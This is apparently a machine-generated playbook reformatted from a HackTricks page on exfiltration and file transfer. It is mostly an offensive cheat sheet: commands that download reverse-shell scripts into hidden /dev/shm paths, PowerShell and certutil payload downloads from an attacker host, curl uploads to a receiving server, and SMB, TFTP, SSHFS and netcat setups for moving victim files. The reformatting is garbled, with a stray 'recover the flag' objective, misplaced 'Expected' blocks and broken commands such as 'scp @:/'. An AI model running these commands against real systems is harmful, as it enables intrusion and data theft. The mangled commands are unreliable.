# Exfiltration

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6742048371982C8C`
> Repository: shishirsub10/hacktricks
> Original path: generic-methodologies-and-resources/exfiltration.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/generic-methodologies-and-resources/exfiltration.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Check https://lots-project.com/ to find commonly whitelisted domains that can be abused

## Concept

Check https://lots-project.com/ to find commonly whitelisted domains that can be abused

## Objective

Reproduce the documented solution for Exfiltration and recover the flag.

## Prerequisites

- Install: python3 -m pip install --user uploadserver; pip3 install pyftpdlib; sudo npm install -g ftp-srv --save

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Copy\&Paste Base64
- HTTP
- HTTP (command 2)
- Upload files

## Tools

curl, wget, netcat, python, file, openssl, impacket

## Phases

### analysis: Copy\&Paste Base64

Linux Windows

```bash
base64 -w0  #Encode file
base64 -d file #Decode file
```

**Expected:** certutil -encode payload.dll payload.b64
certutil -decode payload.b64 payload.dll

### analysis: HTTP

Linux Windows

```bash
wget {target_ip}:8000/tcp_pty_backconnect.py -O /dev/shm/.rev.py
wget {target_ip}:8000/tcp_pty_backconnect.py -P /dev/shm
curl {target_ip}:8000/shell.py -o /dev/shm/shell.py
fetch {target_ip}:8000/shell.py #FreeBSD
```

### analysis: HTTP (command 2)

Linux Windows

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64
bitsadmin /transfer transfName /priority high http://example.com/examplefile.pdf C:\downloads\examplefile.pdf

#PS
(New-Object Net.WebClient).DownloadFile("http://{target_ip}:80/taskkill.exe","C:\Windows\Temp\taskkill.exe")
Invoke-WebRequest "http://{target_ip}:80/taskkill.exe" -OutFile "taskkill.exe"
wget "http://{target_ip}/nc.bat.exe" -OutFile "C:\ProgramData\unifivideo\taskkill.exe"

Import-Module BitsTransfer
Start-BitsTransfer -Source $url -Destination $output
#OR
Start-BitsTransfer -Source $url -Destination $output -Asynchronous
```

### exploitation: Upload files

SimpleHttpServerWithFileUploads SimpleHttpServer printing GET and POSTs (also headers) Python module uploadserver:

```bash
# Listen to files
python3 -m pip install --user uploadserver
python3 -m uploadserver
# With basic auth:
# python3 -m uploadserver --basic-auth hello:world

# Send a file
curl -X POST http://HOST/upload -H -F 'files=@file.txt'
# With basic auth:
# curl -X POST http://HOST/upload -H -F 'files=@file.txt' -u hello:world
```

### analysis: SMB

Kali as server Or create a smb share using samba: Windows

```bash
kali_op1> impacket-smbserver -smb2support kali `pwd` # Share current directory
kali_op2> smbserver.py -smb2support name /path/folder # Share a folder
#For new Win10 versions
impacket-smbserver -smb2support -user test -password test test `pwd`
```

**Expected:** apt-get install samba
mkdir /tmp/smb
chmod 777 /tmp/smb
#Add to the end of /etc/samba/smb.conf this:
[public]
    comment = Samba on Ubuntu
    path = /tmp/smb
    read only = no
    browsable = yes
    guest ok = Yes
#Start samba
service smbd restart

### analysis: SMB (command 2)

Kali as server Or create a smb share using samba: Windows

```bash
CMD-Wind> \\{target_ip}\path\to\exe
CMD-Wind> net use z: \\{target_ip}\test /user:test test #For SMB using credentials

WindPS-1> New-PSDrive -Name "new_disk" -PSProvider "FileSystem" -Root "\\{target_ip}\kali"
WindPS-2> cd new_disk:
```

**Expected:** apt-get install samba
mkdir /tmp/smb
chmod 777 /tmp/smb
#Add to the end of /etc/samba/smb.conf this:
[public]
    comment = Samba on Ubuntu
    path = /tmp/smb
    read only = no
    browsable = yes
    guest ok = Yes
#Start samba
service smbd restart

### analysis: SCP

The attacker has to have SSHd running.

```bash
scp @:/
```

### analysis: SSHFS

If the victim has SSH, the attacker can mount a directory from the victim to the attacker.

```bash
sudo apt-get install sshfs
sudo mkdir /mnt/sshfs
sudo sshfs -o allow_other,default_permissions @:/ /mnt/sshfs/
```

### exploitation: Upload file to victim

thanks to @BinaryShadow\_

```bash
nc -w5 -lvnp 80  file.txt
```

### analysis: **SMTP**

If you can send data to an SMTP server, you can create an SMTP to receive the data with python:

```bash
sudo python -m smtpd -n -c DebuggingServer :25
```

### analysis: TFTP

By default in XP and 2003 (in others it needs to be explicitly added during installation) In Kali, start TFTP server: TFTP server in python: In victim, connect to the Kali server:

```bash
#I didn't get this options working and I prefer the python option
mkdir /tftp
atftpd --daemon --port 69 /tftp
cp /path/tp/nc.exe /tftp
```

### analysis: TFTP (command 2)

By default in XP and 2003 (in others it needs to be explicitly added during installation) In Kali, start TFTP server: TFTP server in python: In victim, connect to the Kali server:

```bash
pip install ptftpd
ptftpd -p 69 tap0 . # ptftp -p
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `generic-methodologies-and-resources/exfiltration.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/generic-methodologies-and-resources/exfiltration.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
